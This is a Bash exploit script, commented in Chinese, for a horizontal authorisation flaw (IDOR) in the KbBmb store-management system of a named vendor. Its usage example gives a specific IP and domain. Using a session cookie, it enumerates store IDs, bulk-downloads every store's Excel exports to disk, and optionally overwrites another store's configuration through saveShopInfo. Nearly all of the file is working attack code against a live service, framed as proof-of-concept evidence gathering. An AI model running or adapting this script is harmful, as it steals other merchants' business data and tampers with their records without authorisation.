#!/usr/bin/env bash
# 优获云 KbBmb 店铺中心 sid 水平越权：excelDownLoad 导出任意店铺 Excel + ParamManager.saveShopInfo 改写任意店铺配置
# 用法: bash kbbmb_sid_idor.sh <源站IP或域名> <Host头> <JSESSIONID> [sid1,sid2,...]
# 例:   bash kbbmb_sid_idor.sh 47.101.41.163 kb.icaipu.cn "$JSESSIONID" 10145,10560
set -u
BASE="http://${1:?源站IP}"
HOSTHDR="${2:?Host头, 如 kb.icaipu.cn}"
COOKIE="JSESSIONID=${3:?登录后的 JSESSIONID}"
SIDS="${4:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
OUT="./out_kbbmb_idor"; mkdir -p "$OUT"
C=(curl -sSk --noproxy '*' -A "$UA" -H "Host: $HOSTHDR" -H "Cookie: $COOKIE")

# --- 0) 若未给 sid，先用 kb.UserShopManager.getShop 枚举店铺列表（含 sid/mid）
if [ -z "$SIDS" ]; then
  echo "### 0) 枚举店铺 sid（kb.UserShopManager.getShop）"
  "${C[@]}" -H 'X-Requested-With: XMLHttpRequest' -H 'Content-Type: application/json;charset=UTF-8' \
    -d '{"para":{},"beanName":"kb.UserShopManager","method":"getShop"}' \
    "$BASE/KbBmb/Manager" -o "$OUT/shops.json"
  head -c 800 "$OUT/shops.json"; echo
  # 粗提 sid 列表（如需精确解析用 jq '[.Data[].sid] | join(",")'）
  SIDS=$(grep -o '"sid":[0-9]*' "$OUT/shops.json" | cut -d: -f2 | paste -sd, -)
  echo "提取到 sid 列表: $SIDS"
fi

# --- 1) 单点越权导出取证（只读）
probe() { # $1=jsp $2=sid
  local jsp="$1" sid="$2"; local b="$OUT/${jsp}_${sid}.xls" h="$OUT/${jsp}_${sid}.hdr"
  "${C[@]}" -D "$h" -o "$b" "$BASE/KbBmb/${jsp}.jsp?sid=${sid}&sname=x"
  printf '%-26s sid=%-8s ' "$jsp" "$sid"
  grep -iE '^(HTTP/|Content-Type)' "$h" | tr -d '\r' | paste -sd' '
  printf '  size=%s  file=%s\n' "$(stat -c%s "$b" 2>/dev/null)" "$(file -b "$b" | cut -c1-40)"
}

echo "### 1) 单店越权导出（会话只属部分店铺，但任意 sid 都出文件即为越权）"
FIRST=$(echo "$SIDS" | cut -d, -f1)
probe excelDownLoad      "$FIRST"
probe excelDownLoadTable "$FIRST"

# --- 2) 批量导出：24 店 × 2 接口，统计 200 与最大体积
echo "### 2) 批量导出（sid 列表逐个）"
ok=0; total=0; maxsize=0
for sid in $(echo "$SIDS" | tr ',' ' '); do
  for jsp in excelDownLoad excelDownLoadTable; do
    total=$((total+1))
    code=$("${C[@]}" -o "$OUT/${jsp}_${sid}.xls" -w '%{http_code}' "$BASE/KbBmb/${jsp}.jsp?sid=${sid}&sname=x")
    sz=$(stat -c%s "$OUT/${jsp}_${sid}.xls" 2>/dev/null || echo 0)
    [ "$code" = "200" ] && ok=$((ok+1))
    [ "$sz" -gt "$maxsize" ] && maxsize=$sz
  done
done
echo "200 命中: $ok / $total   最大文件: ${maxsize}B   落盘: $OUT/"

# --- 3) 写侧越权（会改数据！先用无害值，回读后恢复）
echo "### 3) ParamManager.saveShopInfo 跨店写入（示例 sid=$FIRST，请确认无害后再执行）"
read -r -p "确认对 sid=$FIRST 写入测试值? [y/N] " a
if [ "$a" = "y" ]; then
  "${C[@]}" -H 'X-Requested-With: XMLHttpRequest' -H 'Content-Type: application/json;charset=UTF-8' \
    -d "{\"para\":{\"mid\":\"$(grep -o "\"sid\":$FIRST[^}]*\"mid\":[0-9]*" "$OUT/shops.json" | grep -o 'mid":[0-9]*' | cut -d: -f2 || echo 0)\",\"sid\":\"$FIRST\",\"tel\":\"0513-TEST9\"},\"beanName\":\"kb.ParamManager\",\"method\":\"saveShopInfo\"}" \
    "$BASE/KbBmb/Manager"; echo
  echo "# 期望 {\"Status\":true,\"Msg\":\"success\",\"Data\":null}；随后回读并恢复原 tel"
fi

# 判据: 1) 导出 200 + application/vnd.ms-excel + file=CDFV2 Microsoft Excel，且 sid 不属于本会话店铺
#       2) saveShopInfo Status=true 且回读字段已变